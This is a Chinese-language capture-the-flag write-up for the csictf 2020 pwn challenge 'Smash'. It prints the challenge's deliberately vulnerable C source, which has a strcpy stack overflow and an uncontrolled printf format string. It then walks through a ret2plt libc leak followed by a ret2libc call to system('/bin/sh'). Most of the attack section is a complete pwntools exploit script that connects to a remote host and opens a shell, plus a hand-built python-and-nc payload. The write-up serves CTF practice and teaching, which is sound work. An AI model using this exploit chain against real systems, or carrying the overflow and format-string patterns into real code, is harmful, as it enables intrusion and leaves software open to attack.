# Smash — csictf 2020 (Pwn)

## 题目信息
- 比赛：CSICTF 2020
- 类别：pwn / binary
- 分值：500
- 作者：alias-rahil
- 描述：`My first C program that says hello, do you want to try it?`
- 题目文件：`hello`（32-bit ELF 可执行文件） + `libc.so.6`（glibc 2.23, 32-bit）
- 靶机环境：Ubuntu 16.04，通过 `xinetd` 监听 TCP 9999 端口，连接后执行 `/ctf/start.sh` -> `./hello`
- 连接方式：`nc target 9999`

## 源代码

题目附带源码（作者 alias-rahil 公开）：

```c
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

void say_hello(char *arg1)
{
	char name[128];
	strcpy(name, arg1);     // [1] 缓冲区溢出：arg1 长度无限制，name 只有 128 字节
	printf("Hello, ");
	printf(name);           // [2] 格式化字符串漏洞：name 由用户控制，无 %s 格式
	printf("!\n");
	return;
}

int main()
{
	setbuf(stdout, NULL);
	setbuf(stdin, NULL);
	setbuf(stderr, NULL);
	int size = 0;
	char *arg1 = (char*) malloc(0);
	printf("What's your name?\n");
	while (1)                 // 逐字符读取，遇到 '\n' 结束，并动态 realloc
	{
		char temp;
		scanf("%c", &temp);
		++size;
		arg1 = (char*) realloc(arg1, size* sizeof(char));
		if (temp == '\n')
		{
			arg1[size - 1] = '\0';
			break;
		}
		else
		{
			arg1[size - 1] = temp;
		}
	}
	say_hello(arg1);
	free(arg1);
	return 0;
}
```

编译命令（无栈保护、无 PIE、32-bit、栈对齐 4 字节）：
```
gcc -m32 -mpreferred-stack-boundary=2 -fno-stack-protector -o hello -no-pie main.c
```

## 二进制与漏洞分析

### 二进制保护（checksec）
- **Arch**：32-bit x86 (i386)
- **RELRO**：Partial RELRO（`.got.plt` 可写）
- **Stack Canary**：无（`-fno-stack-protector`）
- **NX**：开启（栈不可执行）
- **PIE**：关闭（`-no-pie`，固定加载基址 `0x08048000`）

> 关键点：无 Canary + 无 PIE 意味着可以稳定覆盖返回地址，且 PLT/GOT 地址固定。

### 两个漏洞

1. **栈缓冲区溢出（`strcpy`）**
   `say_hello` 中 `char name[128]` 用 `strcpy(name, arg1)` 拷贝用户输入，`arg1` 长度由 `main` 中逐字符读取得到（无上限）。可溢出 `name` 覆盖保存的 EBP 与返回地址。
   - `name` 距返回地址偏移 = **136 字节**（128 字节 buffer + 8 字节对齐/保存寄存器，Ghidra 中记作 `local_88`，0x88 = 136）。

2. **格式化字符串漏洞（`printf(name)`）**
   `name` 完全由用户控制且直接作为 `printf` 的格式串参数，可用于任意栈/内存泄露。但作者实测：**格式串泄露 libc 在远程不稳定**（栈位置偏移随环境变化），因此推荐用下面的 **ret2plt 泄露法**，更稳定可靠。

### 关键地址（已从本地 `hello` 与 `libc.so.6` 验证）

二进制 `hello`（无 PIE，地址固定）：
| 符号 | 地址 |
|------|------|
| `puts@plt` | `0x080484b0` |
| `puts@got` | `0x0804a024` |
| `main` | `0x0804865d` |
| `say_hello` | `0x08048606` |

libc `libc.so.6`（glibc 2.23, 32-bit）中的偏移：
| 符号 | libc 偏移 |
|------|----------|
| `puts` | `0x5f150` |
| `system` | `0x3a950` |
| `"/bin/sh"` | `0x15910b` |

## 解题思路：ret2plt 泄露 libc → ret2libc 拿 shell

整体流程分两轮交互（一次连接需要触发两次输入，所以第一轮 ret 到 `main` 让程序再来一遍）：

### 第一轮：用 `puts` 泄露 libc 运行时地址（ret2plt leak）

利用溢出构造这样的栈布局（32-bit cdecl 调用约定：参数在返回地址之后）：

```
[136 字节填充 A] | [puts@plt] | [返回地址 -> main] | [puts@got]
```

- 覆盖返回地址为 `puts@plt`，使程序在 `say_hello` 返回时转而调用 `puts`；
- `puts` 的返回地址设为 `main`（`0x0804865d`），泄露完自动回到 `main` 再读一次输入；
- `puts` 的参数设为 `puts@got`（`0x0804a024`）——这会让 `puts` 打印出 GOT 中存放的 `puts` 真实运行时地址（4 字节，小端）。

泄露后计算：
```
libc_base = puts_runtime_addr - 0x5f150
system    = libc_base + 0x3a950
binsh     = libc_base + 0x15910b
```

### 第二轮：ret2libc 调用 `system("/bin/sh")`

回到 `main` 后再次溢出：

```
[136 字节填充 A] | [system] | [任意4字节 dummy 返回] | ["/bin/sh" 地址]
```

- 返回地址改为 `system`；
- 后面跟 4 字节 dummy 返回地址（随便填，比如 `0x41414141`）；
- 再后面是 `system` 的参数 = `"/bin/sh"` 字符串地址。

执行后即获得 shell，`cat flag.txt` 读取 flag。

## 完整 exploit 脚本（pwntools）

```python
#!/usr/bin/env python3
from pwn import *

# ---- 配置 ----
context.arch = 'i386'
context.bits = 32

elf = ELF('./hello')                # 本地二进制
libc = ELF('./libc.so.6')           # 题目附带的 libc (glibc 2.23, 32-bit)

# 远程连接（题目容器）
io = remote('target', 9999)

# 接收 "What's your name?"
io.recvline() if io.can_recv(1) else None

# ---- 关键地址（已验证） ----
puts_plt = 0x080484b0      # elf.plt['puts']
puts_got = 0x0804a024      # elf.got['puts']
main_addr = 0x0804865d     # elf.symbols['main']

# ---- 第一轮：ret2plt 泄露 puts 运行时地址 ----
payload1 = flat(
    b'A' * 136,            # 填充到返回地址
    puts_plt,             # 覆盖返回地址 -> puts@plt
    main_addr,             # puts 返回后回到 main（再次读取输入）
    puts_got,              # puts 的参数 = puts@got -> 打印 puts 真实地址
)
io.sendline(payload1)

# 先把 "Hello, ...!" 那一行吃掉
io.recvline()              # "Hello, AAAAAA...!"

# 读取泄露的 4 字节 puts 地址（小端，可能含 \x00 截断后补齐）
puts_leak = io.recv(4)
puts_runtime = u32(puts_leak.ljust(4, b'\x00'))
log.success(f'puts @ libc = {hex(puts_runtime)}')

# 吃掉泄露后的换行/杂项，并等待 "What's your name?" 提示（回到 main）
io.recvuntil(b"What's your name?\n")

# ---- 计算 libc 基址与目标地址 ----
libc.address = puts_runtime - libc.symbols['puts']   # = puts_runtime - 0x5f150
system_addr = libc.address + libc.symbols['system'] # libc_base + 0x3a950
binsh_addr  = next(libc.search(b'/bin/sh\x00'))       # libc_base + 0x15910b
log.success(f'libc base = {hex(libc.address)}')
log.success(f'system    = {hex(system_addr)}')
log.success(f'/bin/sh   = {hex(binsh_addr)}')

# ---- 第二轮：ret2libc 调 system("/bin/sh") ----
payload2 = flat(
    b'A' * 136,            # 填充到返回地址
    system_addr,           # 返回地址 -> system
    0x41414141,            # system 的返回地址（dummy）
    binsh_addr,            # system 的参数 = "/bin/sh"
)
io.sendline(payload2)

# ---- 拿到 shell，读 flag ----
io.interactive()
# 在交互 shell 中执行：
#   cat flag.txt
```

### 纯手工命令行版（无需 pwntools，便于理解）

如果环境没有 pwntools，也可用下面方式手搓 payload（`printf` + `nc` + `python2/3`）：

```bash
# 第一轮 payload（泄露 puts）
python3 -c '
import sys
puts_plt = b"\xb0\x84\x04\x08"
main_addr= b"\x5d\x86\x04\x08"
puts_got = b"\x24\xa0\x04\x08"
sys.stdout.buffer.write(b"A"*136 + puts_plt + main_addr + puts_got + b"\n")
' | nc target 9999 | xxd | head   # 观察 puts 地址字节
```

> 注意：手搓版需要解析泄露字节并拼接第二轮 payload，建议直接用 pwntools 版以获得稳定 shell。

## 运行示例（关键输出）

```
[+] puts @ libc = 0xf7...xxxx
[+] libc base = 0xf7...0000
[+] system    = 0xf7...
[+] /bin/sh   = 0xf7...
[*] Switching to interactive mode
$ cat flag.txt
***REDACTED***
```

## Flag

成功拿到 shell 后，执行 `cat flag.txt` 得到 flag：

```
***REDACTED***
```

## 关键技巧总结

1. **识别双重漏洞**：`strcpy` 溢出 + `printf(name)` 格式串；本题两者都能泄露 libc，但 ret2plt 泄露法在远程更稳定（推荐）。
2. **32-bit cdecl 调用约定**：覆盖返回地址后，紧随其后是“新返回地址”，再之后才是“函数参数”。
3. **ret2plt 泄露 libc**：调用 `puts@plt`，参数为 `puts@got`，泄露 GOT 中 `puts` 真实地址；返回到 `main` 实现二次输入。
4. **两轮利用**：第一轮泄露，第二轮 ret2libc（`system` + `"/bin/sh"`），偏移均为 136 字节。
5. **libc 偏移以题目附带 libc 为准**：`puts=0x5f150`、`system=0x3a950`、`"/bin/sh"=0x15910b`（glibc 2.23, 32-bit）。

## 参考
- https://dunsp4rce.github.io/csictf-2020/pwn/2020/07/22/Smash.html (by AnandSaminathan)
- https://github.com/crypt0n1te/Write-Ups/blob/master/csictf-2020/pwn/smash.md (by crypt0nite / Ironstone)
- https://github.com/muzh7/CSICTF2020/tree/main/Pwn/Smash (作者仓库)